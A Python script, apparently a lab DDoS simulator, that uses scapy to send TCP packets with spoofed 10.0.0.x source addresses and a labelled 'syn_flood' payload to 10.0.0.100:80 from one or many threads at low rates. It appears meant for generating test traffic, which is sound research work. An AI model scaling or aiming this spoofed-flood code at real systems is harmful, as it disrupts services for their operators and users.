#!/usr/bin/env python3

import socket
import time
import threading
import random
import sys
from scapy.all import IP, TCP, Raw, send

class DDoSAttacker:
    def __init__(self, target_ip, target_port, host_ip):
        self.target_ip = target_ip
        self.target_port = target_port
        self.host_ip = host_ip
        self.running = False
        
    def generate_malicious_packet(self):
        """Generate packet with DDoS payload"""
        payload = f"DDoS=true&attack_type=syn_flood&timestamp={time.time()}"
        packet = IP(src=self.host_ip, dst=self.target_ip) / \
                TCP(sport=random.randint(1024, 65535), dport=self.target_port) / \
                Raw(load=payload)
        return packet
    
    def send_packets(self, count=1, interval=0.1):
        """Send malicious packets"""
        for i in range(count):
            if not self.running:
                break
            packet = self.generate_malicious_packet()
            send(packet, verbose=0)
            time.sleep(interval)
    
    def start_attack(self, duration=10, packet_rate=1):
        """Start DDoS attack simulation"""
        self.running = True
        end_time = time.time() + duration
        
        print(f"Host {self.host_ip} starting attack on {self.target_ip}:{self.target_port}")
        
        while time.time() < end_time and self.running:
            self.send_packets(count=packet_rate, interval=1.0/packet_rate)
        
        print(f"Host {self.host_ip} attack completed")

def simulate_single_host():
    """Simulate single malicious host"""
    attacker = DDoSAttacker("10.0.0.100", 80, "10.0.0.1")
    attacker.start_attack(duration=5, packet_rate=2)

def simulate_multiple_hosts(num_hosts):
    """Simulate multiple malicious hosts"""
    threads = []
    target_ip = "10.0.0.100"
    
    for i in range(1, num_hosts + 1):
        host_ip = f"10.0.0.{i}"
        attacker = DDoSAttacker(target_ip, 80, host_ip)
        thread = threading.Thread(target=attacker.start_attack, 
                                args=(10, random.randint(1, 5)))
        threads.append(thread)
    
    # Start all threads
    for thread in threads:
        thread.start()
        time.sleep(0.1)  # Stagger startup
    
    # Wait for all threads to complete
    for thread in threads:
        thread.join()

if __name__ == "__main__":
    if len(sys.argv) > 1:
        num_hosts = int(sys.argv[1])
        if num_hosts == 1:
            simulate_single_host()
        else:
            simulate_multiple_hosts(num_hosts)
    else:
        print("Usage: python3 ddos_simulator.py <number_of_hosts>")